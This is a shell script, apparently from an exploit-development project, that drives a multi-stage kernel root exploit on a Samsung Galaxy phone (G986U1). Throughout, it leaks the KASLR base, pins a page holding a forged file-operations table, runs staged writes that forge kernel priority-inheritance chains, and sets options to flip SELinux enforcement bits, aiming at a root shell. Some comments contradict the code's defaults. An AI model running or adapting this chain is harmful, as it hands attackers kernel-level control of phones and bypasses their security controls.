#!/system/bin/sh
# Device-side port of tools/run_a59_g986.sh (four-phase G986U1 uid=0 chain).
#
# 2026-12-06: the arm window is now observable end to end.
#   - every phase change carries t=<epoch> and the pid that owns it
#   - the catcher pid is recovered from its own "prepared" line and sampled
#     (/proc/<pid>/stat state + wchan) for the whole result wait, so a live but
#     silent catcher can be told apart from a killed one in the log alone
#   - GL_ARM_FAIL=refuse|timeout forces a failed arm so the abort teardown is
#     exercised on purpose; the runner then releases the parked stages/holder
#     and reports whether the kernel is still up
R=/data/local/tmp/gl
PRE=${LD_PRELOAD:-$R/ionstack_preload.g49.so}
unset LD_PRELOAD
PROOF_TOKEN="HYJ1_VMLINUX_8588FE8A0478E9DF_DEFEX4B87CC_OVL3F6CCC_REVERT68A74_DISP540834_GETRESUID156_SETEXEC_SHELL_V1"
ROUTE=taskwork-native-setexec-shell-root
GL_ARM_FAIL=${GL_ARM_FAIL:-0}
GL_ARM_WAIT_MS=${GL_ARM_WAIT_MS:-360000}
cd "$R" || exit 1
[ -f "$PRE" ] || { echo "error: payload $PRE missing"; exit 1; }
# The hybrid landing is closed on this firmware (it resets the phone, measured
# in both runners).  Arming must be opted in explicitly.
if [ "${GL_ALLOW_ARM:-0}" != 1 ]; then
  echo "[gl] arm-refused: set GL_ALLOW_ARM=1 to arm (closed route)"
  exit 9
fi
STAMP() { date +%s; }
sample() { # pid tag
  _p=$1; _t=$2
  [ -n "$_p" ] || return 0
  _s=$(awk '{print $3}' "/proc/$_p/stat" 2>/dev/null)
  _w=$(cat "/proc/$_p/wchan" 2>/dev/null)
  echo "[gl] sample t=$(STAMP) tag=$_t pid=$_p state=${_s:-gone} wchan=${_w:-none}"
}
stage_pids() { ps -A -o PID,NAME 2>/dev/null | awk '/smg781w_hybrid/ {print $1}'; }

BOOT_ID=$(cat /proc/sys/kernel/random/boot_id 2>/dev/null)
# No sync() during the hybrid stage window: upstream records that any open()/spin
# between stage-a and stage-b is the suspect for the pre-window panic, and a 1 Hz
# sync loop is exactly that.  It starts at arming instead, so the arm/chain trace
# still survives a panic.
SYNC_LOOP=none
rm -f "$R/.sync.stop"
TOKEN=$(cat "$R/.att" 2>/dev/null)
echo "[gl] start t=$(STAMP) boot_id=$BOOT_ID uptime=$(cut -d' ' -f1 /proc/uptime) face=$GL_ARM_FAIL arm_wait_ms=$GL_ARM_WAIT_MS token=${TOKEN:-none}"
echo "[gl] phase 1: perf KASLR leak"
BASE=
for k in 1 2 3 4 5; do
  rm -f kaslr.log
  nohup setsid ./ionstack_perf_target --workload=getresuid --sample-ms=2500 --freq=8000 --attempts=6 --hold-sec=1800 > kaslr.log 2>&1 </dev/null & echo $! > kaslr.pid
  for i in $(seq 1 90); do
    BASE=$(grep -ao "kaslr_base=0x[0-9a-f]*" kaslr.log 2>/dev/null | tail -n1 | cut -d= -f2)
    [ -n "$BASE" ] && break; sleep 1
  done
  KPID=$(cat kaslr.pid 2>/dev/null)
  [ -n "$KPID" ] && kill $KPID 2>/dev/null
  [ -n "$BASE" ] && break
  echo "[gl] leak-retry $k failed t=$(STAMP)"
  sleep 2
done
echo "[gl] kaslr_base=${BASE:-none} t=$(STAMP)"

# The leaker is only needed for the base; drop it so it cannot hold pages.
KPID=$(cat kaslr.pid 2>/dev/null)
if [ -n "$KPID" ]; then kill $KPID 2>/dev/null; sleep 1; fi
echo "[gl] leaker stopped pid=${KPID:-none} t=$(STAMP)"
hexadd() {
  # toybox sh on this device has only 32-bit signed arithmetic: $((4294967168/16))
  # is -8, and a hex literal >= 0x80000000 parses negative. The original helper
  # therefore produced junk pointers (0x0ae0f9400ae0f9c0 instead of
  # 0xffffff800ae0f9c0) and the kernel died. Add digit by digit instead: every
  # intermediate value here stays below 32.
  b=$(printf "%s" "$1" | cut -c3-)
  while [ ${#b} -lt 16 ]; do b=0$b; done
  case "$2" in -*) sg=-; o=${2#-} ;; *) sg=+; o=$2 ;; esac
  o=${o#0x}
  while [ ${#o} -lt 16 ]; do o=0$o; done
  if [ "$sg" = - ]; then
    # two's complement of the offset: invert every digit, then add one
    i=1; t=; while [ $i -le 16 ]; do d=$(printf "%d" 0x$(printf "%s" "$o" | cut -c$i)); t=$t$(printf "%x" $(( 15 - d ))); i=$((i+1)); done
    i=16; o=; c=1
    while [ $i -ge 1 ]; do d=$(printf "%d" 0x$(printf "%s" "$t" | cut -c$i)); s=$(( d + c )); o=$(printf "%x" $(( s % 16 )))$o; c=$(( s / 16 )); i=$((i-1)); done
  fi
  i=16; r=; c=0
  while [ $i -ge 1 ]; do
    da=$(printf "%d" 0x$(printf "%s" "$b" | cut -c$i)); db=$(printf "%d" 0x$(printf "%s" "$o" | cut -c$i))
    s=$(( da + db + c )); r=$(printf "%x" $(( s % 16 )))$r; c=$(( s / 16 )); i=$((i-1))
  done
  printf "0x%s" "$r"
}
MISC=$(hexadd "$BASE" 0x2CE51E8); TREE_A=$(hexadd "$MISC" 0x308); TREE_B=$(hexadd "$MISC" -8); INIT_TASK=$(hexadd "$BASE" 0x2BAF9C0)
# The holder always shapes the in-page fake task; the waiter value handed to the
# hybrid must be that fake task too, so the forged PI chain never anchors on the
# live init_task.  GL_WAITER_TASK_MODE=init-task restores the old behaviour.
WAITER_MODE=${GL_WAITER_TASK_MODE:-init-task}
HENV="IONSTACK_KASLR_BASE=$BASE IONSTACK_STAGE=fops-page-hold IONSTACK_PAGE_HOLD_SEC=${GL_PAGE_HOLD_SEC:-86400} IONSTACK_KS_COLLISIONS=8 IONSTACK_KS_THREADS=8 IONSTACK_RECLAIM_CORE=1 IONSTACK_RECLAIM_PARTIAL_SLABS=18 IONSTACK_RECLAIM_SPLICE_ORDER_GATE=1 IONSTACK_RECLAIM_REQUIRE_ORDER3=0 IONSTACK_RECLAIM_PFN_IDENTITY=0 IONSTACK_RECLAIM_RELEASE_PREPARE_EARLY=1 IONSTACK_RECLAIM_TARGET_LAST=1 IONSTACK_RECLAIM_PRETARGET_SENDS=0 IONSTACK_RECLAIM_PRETARGET_HOLD=1 IONSTACK_RECLAIM_PRETARGET_LATE=1 IONSTACK_RECLAIM_POSTTARGET_SEARCH=1 IONSTACK_RECLAIM_POSTTARGET_SENDS=8192 IONSTACK_RECLAIM_POSTTARGET_MAX_SOCKETS=32 IONSTACK_RECLAIM_VALIDATE_CONTENT=1 IONSTACK_RECLAIM_REQUIRE_CONTENT=1 IONSTACK_FOPS_PI_WAITERS=0 IONSTACK_FOPS_PI_LEFTMOST=0 IONSTACK_FOPS_PI_NODE_SAFE=0 IONSTACK_FOPS_PI_RB_SHAPE=target-right IONSTACK_FOPS_LOCK_OWNER_MODE=${GL_LOCK_OWNER_MODE:-init-task} IONSTACK_T878U_ALLOW_OWNERLESS_PI=1 IONSTACK_FOPS_LOCK_WAITERS=1 IONSTACK_FOPS_WAIT_LOCK_WORD=0 IONSTACK_FOPS_WAITER_PRIO=100 IONSTACK_FOPS_WAITER_TASK_MODE=$WAITER_MODE"
[ -n "${GL_PAGE_OBSERVE:-}" ] && HENV="$HENV IONSTACK_PAGE_OBSERVE=$GL_PAGE_OBSERVE"
[ -n "${GL_PAGE_OBSERVE_WAITERS:-}" ] && HENV="$HENV IONSTACK_PAGE_OBSERVE_WAITERS=$GL_PAGE_OBSERVE_WAITERS"
HENV="$HENV IONSTACK_PAGE_OBSERVE_LOG=/data/local/tmp/gl/page-observe.log"
echo "[gl] phase 2: page holder t=$(STAMP)"
rm -f holder.log
nohup setsid sh -c "LD_PRELOAD=./ionstack_preload.g49.so $HENV /system/bin/toybox true" > holder.log 2>&1 </dev/null &
# The holder's kernel-snitch preparation takes 100-200 s on this phone and
# varies with the KASLR brute force, so the wait is longer than the old 120 s.
for i in $(seq 1 900); do
  HOLD=$(grep -a "stage fops-page-hold hold-ready " holder.log 2>/dev/null | tail -n1)
  [ -n "$HOLD" ] && break; sleep 1
done
[ -n "${HOLD:-}" ] || { echo "error: holder never ready t=$(STAMP)"; tail -n 20 holder.log; exit 1; }
HOLD_PID=$(ps -A -o PID,PPID,NAME 2>/dev/null | awk '$2==1 && $3 ~ /toybox/ {print $1; exit}')
# Any early exit (stage safe-miss, arm refusal, timeout) must still leave no
# parked hybrid stage or shaper behind, so the failure path cannot strand the
# device with a forged page pinned.
CLEANED=0
cleanup() {
  [ "$CLEANED" = 1 ] && return 0
  CLEANED=1
  rm -f "$R/a59-arm"
  touch "$R/.sync.stop"
  # Parked stages and the page holder are NOT killed here.  Once the fake fops
  # table is installed, releasing the pinned page panics the kernel (observed
  # 15:50 on boot 79e05f3d), so only the arm file is withdrawn; GL_CLEAN_KILL=1
  # opts back in to the old destructive sweep.
  if [ "${GL_CLEAN_KILL:-0}" = 1 ]; then
    for p in ${SA:-} ${SB:-}; do kill -TERM "$p" 2>/dev/null; done
    sleep 1
    for p in ${SA:-} ${SB:-}; do kill -KILL "$p" 2>/dev/null; done
    if [ -n "${HOLD_PID:-}" ]; then kill -TERM "$HOLD_PID" 2>/dev/null; sleep 1; kill -KILL "$HOLD_PID" 2>/dev/null; fi
  fi
  echo "[gl] cleanup t=$(STAMP) stages=${SA:-none}/${SB:-none} holder=${HOLD_PID:-none} arm_removed=1 kill=${GL_CLEAN_KILL:-0} uptime=$(cut -d' ' -f1 /proc/uptime)"
}
trap cleanup EXIT
FAKE_FOPS=$(echo "$HOLD" | sed -n "s/.* fake_fops=\([0-9a-f]*\).*/0x\1/p")
FAKE_LOCK=$(echo "$HOLD" | sed -n "s/.* fake_lock=\([0-9a-f]*\).*/0x\1/p")
FAKE_LOCK2=$(echo "$HOLD" | sed -n "s/.* fake_lock2=\([0-9a-f]*\).*/0x\1/p")
# The hybrid stamps this value into the waiter's task field.  Pointing it at the
# in-page fake task (instead of the live init_task) keeps the forged PI chain
# inside the held page: nothing in the scheduler then walks it.
FAKE_TASK=$(echo "$HOLD" | sed -n "s/.* fake_task=\([0-9a-f]*\).*/0x\1/p")
# The holder's fake_task= field is not a usable forgery: across boots it printed
# absent, 0 and 0xf.  The runs that reached chain1-armed/parent-trigger all
# stamped init_task, so the waiter task is pinned to init_task and the holder
# field is only reported for the record.
WAITER_MODE=${GL_WAITER_TASK_MODE:-fake-task}
if [ "$WAITER_MODE" = "fake-task" ] && [ -n "$FAKE_FOPS" ]; then
  # The payload builds an in-page fake task at payload_base + 0x3200, which is
  # fake_fops + 0x2200 (0x3200 - FOPS_OFF 0x1000).  Stamping that address keeps
  # the forged PI chain inside the held page, so rt_mutex_adjust_prio_chain never
  # locks a live task's pi_lock.  That is what makes the requeue survivable:
  # runs with requeue landing plus init_task died ~2 s after the park, while the
  # copyout itself is not fatal.
  WAITER_TASK=$(hexadd "$FAKE_FOPS" 0x2200)
  echo "[gl] waiter-task mode=fake-task value=$WAITER_TASK from fake_fops=$FAKE_FOPS"
else
  WAITER_TASK=$INIT_TASK
  WAITER_MODE=init-task
fi
[ -n "$FAKE_TASK" ] && [ "$FAKE_TASK" != "$INIT_TASK" ] && \
  echo "[gl] note: holder fake_task=$FAKE_TASK (derived value used instead)"
echo "[gl] holder-ready t=$(STAMP) fake_fops=$FAKE_FOPS fake_lock=$FAKE_LOCK fake_lock2=$FAKE_LOCK2 fake_task=${FAKE_TASK:-none} waiter_task=$WAITER_TASK waiter_mode=$WAITER_MODE"
SRV=/data/local/tmp/smg781w_a68_server
rm -rf $SRV; mkdir -p $SRV; chmod 0711 $SRV; cp -f $R/a59_server.so $SRV/a59_server.so; chmod 0444 $SRV/a59_server.so
SVC=smg986u1.g49; NONCE=0000000000000000000000000000000000000000000000000000000000000000
ARM=$R/a59-arm; rm -f "$ARM"
ARM_NONCE="G986A59:$(date +%s):$BASE"
# Extra catcher env, appended only when the caller names a value.  An empty
# IONSTACK_SELINUX_CVE_STATE is a request without opt-in, so it is never set
# here unless the caller asks for it.
EXTRA_ENV=
[ -n "${GL_SKIP_CONSUME:-}" ] && EXTRA_ENV="$EXTRA_ENV IONSTACK_SKIP_CONSUME=$GL_SKIP_CONSUME"
[ -n "${GL_SKIP_SETATTR:-}" ] && EXTRA_ENV="$EXTRA_ENV IONSTACK_SKIP_SETATTR=$GL_SKIP_SETATTR"
[ -n "${GL_FUTEX_TRIGGER:-}" ] && EXTRA_ENV="$EXTRA_ENV IONSTACK_FUTEX_TRIGGER=$GL_FUTEX_TRIGGER"
[ -n "${GL_FUTEX_TRIGGER_RELEASE_MS:-}" ] && EXTRA_ENV="$EXTRA_ENV IONSTACK_FUTEX_TRIGGER_RELEASE_MS=$GL_FUTEX_TRIGGER_RELEASE_MS"
[ -n "${GL_FUTEX_TRIGGER_TIMEOUT_MS:-}" ] && EXTRA_ENV="$EXTRA_ENV IONSTACK_FUTEX_TRIGGER_TIMEOUT_MS=$GL_FUTEX_TRIGGER_TIMEOUT_MS"
[ -n "${GL_FUTEX_TRIGGER_MAX_MS:-}" ] && EXTRA_ENV="$EXTRA_ENV IONSTACK_FUTEX_TRIGGER_MAX_MS=$GL_FUTEX_TRIGGER_MAX_MS"
[ -n "${GL_FUTEX_TRIGGER_GATE_MS:-}" ] && EXTRA_ENV="$EXTRA_ENV IONSTACK_FUTEX_TRIGGER_GATE_MS=$GL_FUTEX_TRIGGER_GATE_MS"
[ -n "${GL_SELINUX_CVE_STATE:-}" ] && EXTRA_ENV="$EXTRA_ENV IONSTACK_SELINUX_CVE_STATE=$GL_SELINUX_CVE_STATE"
# Route R5: flip the cached AVC node's permissive flag (no sysfs write).
[ -n "${GL_SELINUX_AVC_NODE:-}" ] && EXTRA_ENV="$EXTRA_ENV IONSTACK_SELINUX_AVC_NODE=$GL_SELINUX_AVC_NODE"
[ -n "${GL_SELINUX_RESTORE:-}" ] && EXTRA_ENV="$EXTRA_ENV IONSTACK_SELINUX_RESTORE=$GL_SELINUX_RESTORE"
[ -n "${GL_PSELECT_ATTEMPTS:-}" ] && EXTRA_ENV="$EXTRA_ENV IONSTACK_PSELECT_ROUTE_ATTEMPTS=$GL_PSELECT_ATTEMPTS"
[ -n "${GL_INSTALL_ATTEMPTS:-}" ] && EXTRA_ENV="$EXTRA_ENV IONSTACK_INSTALL_ATTEMPTS=$GL_INSTALL_ATTEMPTS"
[ -n "${GL_SELINUX_DIRECT:-}" ] && EXTRA_ENV="$EXTRA_ENV IONSTACK_SELINUX_DIRECT=$GL_SELINUX_DIRECT"
[ -n "${GL_SELINUX_EL0MAP:-}" ] && EXTRA_ENV="$EXTRA_ENV IONSTACK_SELINUX_EL0MAP=$GL_SELINUX_EL0MAP"
[ -n "${GL_SELINUX_ADDR:-}" ] && EXTRA_ENV="$EXTRA_ENV IONSTACK_SELINUX_ADDR=$GL_SELINUX_ADDR"
# AVC probe switch and its denial step.  Both are named here: a run that sets
# only the outer shell variable does not reach the catcher, because the catcher
# env is built from this list.
[ -n "${GL_AVC_PROBE:-}" ] && EXTRA_ENV="$EXTRA_ENV IONSTACK_AVC_PROBE=$GL_AVC_PROBE"
[ -n "${GL_AVC_DENY_ONLY:-}" ] && EXTRA_ENV="$EXTRA_ENV IONSTACK_AVC_DENY_ONLY=$GL_AVC_DENY_ONLY"
# Node store and the retry of the enforce write after it.  Both are opt-in and
# only the denial path in the gate honours them.
[ -n "${GL_AVC_NODE_STORE:-}" ] && EXTRA_ENV="$EXTRA_ENV IONSTACK_AVC_NODE_STORE=$GL_AVC_NODE_STORE"
# Mask for the avc_node decision word (default 0x80 = SETENFORCE) and an
# optional restore of the original word after the read-back.
[ -n "${GL_AVC_NODE_MASK:-}" ] && EXTRA_ENV="$EXTRA_ENV IONSTACK_AVC_NODE_MASK=$GL_AVC_NODE_MASK"
[ -n "${GL_AVC_NODE_RESTORE:-}" ] && EXTRA_ENV="$EXTRA_ENV IONSTACK_AVC_NODE_RESTORE=$GL_AVC_NODE_RESTORE"
[ -n "${GL_AVC_RETRY:-}" ] && EXTRA_ENV="$EXTRA_ENV IONSTACK_AVC_RETRY=$GL_AVC_RETRY"
[ -n "${GL_AVC_LOAD_TEST:-}" ] && EXTRA_ENV="$EXTRA_ENV IONSTACK_AVC_LOAD_TEST=$GL_AVC_LOAD_TEST"
echo "[gl] selinux-store-env node_store=${GL_AVC_NODE_STORE:-none} retry=${GL_AVC_RETRY:-none} load_test=${GL_AVC_LOAD_TEST:-none}"
echo "[gl] selinux-env cve=${GL_SELINUX_CVE_STATE:-none} probe=${GL_AVC_PROBE:-none} deny=${GL_AVC_DENY_ONLY:-none} extra=${EXTRA_ENV:-none}"
CENV="IONSTACK_SELINUX_AVC=1 IONSTACK_CONSUMER_MAX_CALLS=1 IONSTACK_CONSUMER_BURST_CALLS=1 IONSTACK_FOPS_GATE_WRITE=1 IONSTACK_FOPS_HOLD_LOG=/data/local/tmp/gl/holder.log IONSTACK_STAGE=fops-write-root IONSTACK_FOPS_ROOT_ROUTE=$ROUTE IONSTACK_A59_NATIVE_SETEXEC_ARM_TOKEN=HYJ1_NATIVE_SETEXEC_SHELL_ROOT_V1_ARMED IONSTACK_A59_NATIVE_SETEXEC_OFFLINE_PROOF=$PROOF_TOKEN IONSTACK_A59_SERVER_SO_PATH=$SRV/a59_server.so IONSTACK_A55_ABSTRACT_NAME=$SVC IONSTACK_A55_AUTH_NONCE=$NONCE IONSTACK_A55_AUTH_UID=2000 IONSTACK_FOPS_PI_RB_SHAPE=target-right IONSTACK_EXPECT_FAKE_FOPS=$FAKE_FOPS IONSTACK_KASLR_BASE=$BASE IONSTACK_FOPS_ROOT_ATTEMPTS=${GL_FOPS_ATTEMPTS:-1} IONSTACK_FOPS_ROOT_RETRY_US=${GL_FOPS_RETRY_US:-0} IONSTACK_FOPS_HOLD_LOG=/data/local/tmp/gl/holder.log IONSTACK_FOPS_ROOT_ARM_FILE=$ARM IONSTACK_FOPS_ROOT_ARM_NONCE=$ARM_NONCE IONSTACK_FOPS_ROOT_ARM_WAIT_MS=$GL_ARM_WAIT_MS IONSTACK_FOPS_FAKE_LOCK=$FAKE_LOCK IONSTACK_FOPS_FAKE_LOCK2=$FAKE_LOCK2$EXTRA_ENV"
echo "[gl] phase 3: catcher t=$(STAMP)"
rm -f catcher.log
nohup setsid sh -c "$CENV LD_PRELOAD=./ionstack_preload.g49.so /system/bin/sh -c :" > catcher.log 2>&1 </dev/null &
PREP=
for i in $(seq 1 60); do PREP=$(grep -a "stage-fops-write-root-prepared " catcher.log 2>/dev/null | tail -n1); [ -n "$PREP" ] && break; sleep 1; done
[ -n "$PREP" ] || { echo "error: catcher never prepared t=$(STAMP)"; tail -n 20 catcher.log; exit 1; }
CPID=$(echo "$PREP" | sed -n "s/.* pid=\([0-9]*\) .*/\1/p")
echo "[gl] catcher-prepared t=$(STAMP) pid=${CPID:-unknown}"
# Pre-cache the security-class AVC node before stage-a starts.  The stages
# write the arm file themselves (HYBRID_ARM_WRITE=1), so the old placement in
# the arm branch could run after the first arm write.  sel_write_context()
# checks (current_sid,2,1) and inserts the node on a miss; the invalid byte
# then fails with EINVAL, so no context changes.  rc=1 (EINVAL or EACCES) is
# expected; rc=0 is unexpected: stop before starting any stage.
if [ "$GL_ARM_FAIL" != refuse ] && [ "$GL_ARM_FAIL" != timeout ]; then
  PRECACHE_CTX=/sys/fs/selinux/context
  PRECACHE_MSG=$(printf 'x' > "$PRECACHE_CTX" 2>&1)
  PRECACHE_RC=$?
  echo "[gl] avc-precache-context t=$(STAMP) file=$PRECACHE_CTX rc=$PRECACHE_RC msg=${PRECACHE_MSG:-none} expect=1"
  if [ "$PRECACHE_RC" = 0 ]; then
    echo "[gl] avc-precache-abort t=$(STAMP) why=rc0_unexpected_not_arming"
    exit 1
  fi
fi
# Crash-state watcher.  It runs in ordinary shell context, outside the
# forged-fops window, so its open()/read() are not the fatal operation the
# post-gate block cannot perform.  It records the status of every child the
# catcher forks, which is where Dumpable/CoreDumping live.
rm -f "$R/crashwatch.log"
(
  # NB: the loop counter must not be reused for the status byte count, and the
  # loop must outlive the arm window: the old code wrote the byte count into the
  # counter, so the watcher quit after one sample and never saw cp-write.
  iter=0; crashed=0
  while [ $iter -lt 3000 ]; do
    pids=$(ps -A -o PID,PPID 2>/dev/null | awk -v p="$CPID" '$2==p {print $1}')
    tp=$(grep -a "crash-parent-child-pid" "$R/a59-entry.log" 2>/dev/null | tail -n1 | sed -n 's/.* v=\([0-9][0-9]*\).*/\1/p')
    [ -n "$tp" ] && pids="$pids $tp"
    # Cred-rewrite probe: sample the forged task itself and the child it forks
    # after the swap, so Uid:/Gid: are read by an unrelated process.
    c2=$(grep -a "cred2-16-child-pid" "$R/a59-entry.log" 2>/dev/null | tail -n1 | sed -n 's/.* v=\([0-9][0-9]*\).*/\1/p')
    for k2 in ${CPID:-} $c2; do
      [ -n "$k2" ] || continue
      echo "== t=$(date +%s) child=$k2 ppid=$CPID token=${TOKEN:-none} tag=cred2" >> "$R/crashwatch.log"
      grep -E "^(Name|State|Pid|PPid|Uid|Gid|CapEff):" "/proc/$k2/status" >> "$R/crashwatch.log" 2>&1
    done
    for k in $pids; do
      echo "== t=$(date +%s) child=$k ppid=$CPID token=${TOKEN:-none}" >> "$R/crashwatch.log"
      grep -E "^(Name|State|Pid|PPid|Uid|Gid|Dumpable|CoreDumping|SigQ|SigPnd|ShdPnd):" "/proc/$k/status" >> "$R/crashwatch.log" 2>&1
      nb=$(wc -c < "/proc/$k/status" 2>/dev/null)
      echo "crash-status-bytes=${nb:-none} pid=$k" >> "$R/crashwatch.log"
      cv=$(grep -a "^CoreDumping:" "/proc/$k/status" 2>/dev/null | tr -d '\t ' | cut -d: -f2)
      echo "crash-coredumping=${cv:-none} pid=$k" >> "$R/crashwatch.log"
    done
    # GL_CP_CRASH=1: crash a *separate* shell, not a child of the forged
    # process.  The dump then belongs to an ordinary uid-2000 task, so the
    # coredump path never walks the forged tree; this is the survivable
    # carrier for the kernel's core_pattern handler.
    if [ "${GL_CP_CRASH:-0}" = 1 ] && [ "$crashed" = 0 ] &&
       grep -aq "phase=cp-write" "$R/a59-entry.log" 2>/dev/null; then
      crashed=1
      echo "crash-shell-launch t=$(date +%s) token=${TOKEN:-none}" >> "$R/crashwatch.log"
      /system/bin/sh -c 'ulimit -c unlimited; kill -SEGV $$' >> "$R/crashwatch.log" 2>&1
      echo "crash-shell-after t=$(date +%s) rc=$?" >> "$R/crashwatch.log"
    fi
    iter=$((iter+1))
    sleep 0.2
  done
) &
echo "[gl] $PREP"
stage() {
  _name=$1; _tree=$2; _lock=$3; _log=$4
  rm -f "$_log"
  stage_pids > "$R/stage.before"
  # Chain unwind is ON by default: with it off the first park's forged linkage
  # stays in the kernel's PI tree while the next stage rewrites the same node.
  # HYBRID_UNLOCK_CHAIN=1 lets the kernel remove that linkage after the write
  # lands.  Measured 2026-12-13: off -> fatal exception about 2 s after the park.
  nohup setsid env HYBRID_UNLOCK_CHAIN="${GL_UNLOCK_CHAIN:-1}" HYBRID_SKIP_REQUEUE="${GL_SKIP_REQUEUE:-0}" HYBRID_HOLD_MS="${HYBRID_HOLD_MS:-0}" HYBRID_ARM_WRITE=1 HYBRID_ARM_HOLD_MS="${HYBRID_ARM_HOLD_MS:-150000}" HYBRID_ARM_FILE="$ARM" HYBRID_ARM_NONCE="$ARM_NONCE" ./smg781w_hybrid_exp32 "$_tree" "$FAKE_FOPS" "$WAITER_TASK" "$_lock" 0 2000 > "$_log" 2>&1 </dev/null &
  _spid=$!
  # A stage that writes the arm file itself and exits cleanly counts as ready
  # (run 41 restructure: no hold_ms park on the forged page).
  for i in $(seq 1 120); do
    grep -aqE "holding exploit threads alive|stage-exit clean no-hold|arm-written path=.* ok=1" "$_log" 2>/dev/null && break
    if ! kill -0 "$_spid" 2>/dev/null; then
      # The stage writes its last line and exits in the same millisecond, so a
      # single grep can run before the line is visible and call a clean stage
      # failed (r5-g8: "stage-a exited without holding" while stage-a.log
      # already ended in "stage-exit clean no-hold").  Poll the log for a
      # bounded second before declaring the stage lost.
      ok=0
      for j in $(seq 1 10); do
        if grep -aqE "holding exploit threads alive|stage-exit clean no-hold|arm-written path=.* ok=1" "$_log" 2>/dev/null; then
          ok=1
          break
        fi
        sleep 0.2
      done
      [ "$ok" = 1 ] && break
      echo "[gl] $_name exited without holding t=$(STAMP)"
      tail -n 15 "$_log"
      return 1
    fi
    [ $((i % 10)) -eq 0 ] && sample "$CPID" catcher
    sleep 1
  done
  grep -aqE "holding exploit threads alive|stage-exit clean no-hold|arm-written path=.* ok=1" "$_log" 2>/dev/null || { echo "error: $_log never held t=$(STAMP)"; tail -n 15 "$_log"; return 1; }
  # Arm gate.  GL_ARM_REQUIRE_CHANNEL=1 (default) refuses to arm unless the
  # stage's own in-stage channel probe reported an open fd to the ashmem node:
  #   install-live-probe in-stage path=/dev/ashmem<boot_id> ... fd=<n> open_errno=0
  # That line is produced by the surviving (skip_requeue) path, unlike
  # writer_verified, which is 0 on that path and only 1 on the requeue path that
  # resets the device.  A stage without the line has no handle for the catcher's
  # store, so arming it would spend the window on a dead page.
  _sc=$(grep -a "stage complete" "$_log" 2>/dev/null | tail -n1)
  [ -n "$_sc" ] && echo "[gl] $_name $_sc"
  _probe=$(grep -a "install-live-probe in-stage" "$_log" 2>/dev/null |
           grep -a "fd=[0-9]" | grep -a "open_errno=0" | tail -n1)
  [ -n "$_probe" ] && echo "[gl] $_name channel ${_probe#*probe }"
  if [ "${GL_ARM_REQUIRE_CHANNEL:-1}" = 1 ] && [ -z "$_probe" ]; then
    echo "[gl] $_name no-channel t=$(STAMP)"
    return 1
  fi
  LAST_STAGE_PID=$(stage_pids | grep -vxF -f "$R/stage.before" | head -n1)
  echo "[gl] $_name held t=$(STAMP) pid=${LAST_STAGE_PID:-unknown} log=$_log"
  return 0
}
# GL_STAGES=ab (default) runs both weaponized writes; a or b runs one.  Only one
# parked waiter per run when a single letter is given.  GL_STAGES=none starts
# only the page holder and the catcher; no smg781w_hybrid stage runs.
case "${GL_STAGES:-ab}" in
  a) NEED_A=1; NEED_B=0;;
  b) NEED_A=0; NEED_B=1;;
  none) NEED_A=0; NEED_B=0;;
  *) NEED_A=1; NEED_B=1;;
esac
echo "[gl] stages mode=${GL_STAGES:-ab} a=$NEED_A b=$NEED_B t=$(STAMP)"
# A stage can miss its scheduler window ("SAFE MISS: scheduler consumer
# skipped; live copyout window was not confirmed"), which ends the attempt with
# no gate and no SELinux step at all.  The holder and the catcher are already
# prepared when that happens, so retry the failed stage inside the same run:
# one more window costs seconds, a whole run costs minutes and a new holder.
STAGE_TRIES=${GL_STAGE_TRIES:-3}
if [ "$NEED_A" = 1 ]; then
  # Settle window between the two parks.  The holder has already parked its
  # waiter in the page; starting stage-a in the same millisecond lets the two
  # parks land adjacent in the scheduler's PI path.  Give the holder park a
  # quiet interval first (GL_HOLDER_SETTLE_MS, default 3 s).
  HOLDER_SETTLE_MS=${GL_HOLDER_SETTLE_MS:-3000}
  echo "[gl] hybrid-unlock-chain=${GL_UNLOCK_CHAIN:-1} t=$(STAMP)"
  echo "[gl] holder-settle t=$(STAMP) ms=$HOLDER_SETTLE_MS"
  sleep $((HOLDER_SETTLE_MS / 1000))
  echo "[gl] holder-settled t=$(STAMP) uptime=$(cut -d' ' -f1 /proc/uptime)"
  echo "[gl] stage-a t=$(STAMP)"
  st=1
  while ! stage stage-a "$TREE_A" "$FAKE_LOCK" stage-a.log; do
    # Panic guard: once a stage has entered the chain (stage-unlock-enter) or
    # run its consumer, its forged linkage can still sit in the kernel's PI
    # tree.  A new stage rewrites the same node, and that is the shape measured
    # as "fatal exception about 2 s after the park" (fops.c stage() comment).
    # So only a stage that never entered the chain may be retried.
    # A clean unwind (chain-unlock ret=0) leaves no forged linkage, so a retry is
    # safe.  A failed unwind (ret=-1) does leave one, and that is the panic
    # shape, so that case aborts instead of retrying.
    if grep -aq "chain-unlock ret=-1" stage-a.log 2>/dev/null; then
      echo "[gl] stage-a unsafe-after-park (unwind failed); not retrying t=$(STAMP)"
      exit 1
    fi
    st=$((st + 1))
    [ "$st" -gt "$STAGE_TRIES" ] && { echo "[gl] stage-a gave up tries=$STAGE_TRIES"; exit 1; }
    echo "[gl] stage-a retry $st t=$(STAMP)"
  done
  SA=$LAST_STAGE_PID
fi
if [ "$NEED_B" = 1 ]; then
  echo "[gl] stage-b t=$(STAMP)"
  st=1
  while ! stage stage-b "$TREE_B" "$FAKE_LOCK2" stage-b.log; do
    if grep -aq "chain-unlock ret=-1" stage-b.log 2>/dev/null; then
      echo "[gl] stage-b unsafe-after-park (unwind failed); not retrying t=$(STAMP)"
      exit 1
    fi
    st=$((st + 1))
    [ "$st" -gt "$STAGE_TRIES" ] && { echo "[gl] stage-b gave up tries=$STAGE_TRIES"; exit 1; }
    echo "[gl] stage-b retry $st t=$(STAMP)"
  done
  SB=$LAST_STAGE_PID
fi
# The 1 Hz fsync exists only so a panic cannot eat the chain trace.  It is now
# OFF by default: the run that first opened the gate (hash 09925e14) reset at
# gate-open with this sync loop as the only new actor, so it is opt-in
# (GL_SYNC=1) instead of opt-out.  It must not
# run in the arm window: the arm file is the first kernel-heavy operation after
# both parks, and a global sync() issued in that instant is exactly the
# open()/spin upstream warns about.  It starts once the gate is actually open.
# Arm ordering note (2026-06-12, attempt 23): gating the arm file on the hold
# stage's `hold-ready` line was removed again.  Attempt 23 armed only after
# hold-ready and the catcher then faulted the kernel on its first post-gate
# action (gate-open, EOF), while attempts 19/20 -- armed without that gate and
# in the same 11-12 s arm window, same payload sha -- survived the window and
# reached the diagnostic with probe_errno=25.  So the landing state is what
# changes the outcome, and forcing the landing earlier only converts an ENOTTY
# into a kernel fault; the ordering question has to be answered inside the
# shaped-page install itself, not by moving the arm earlier or later.
SYNC_LOOP=none
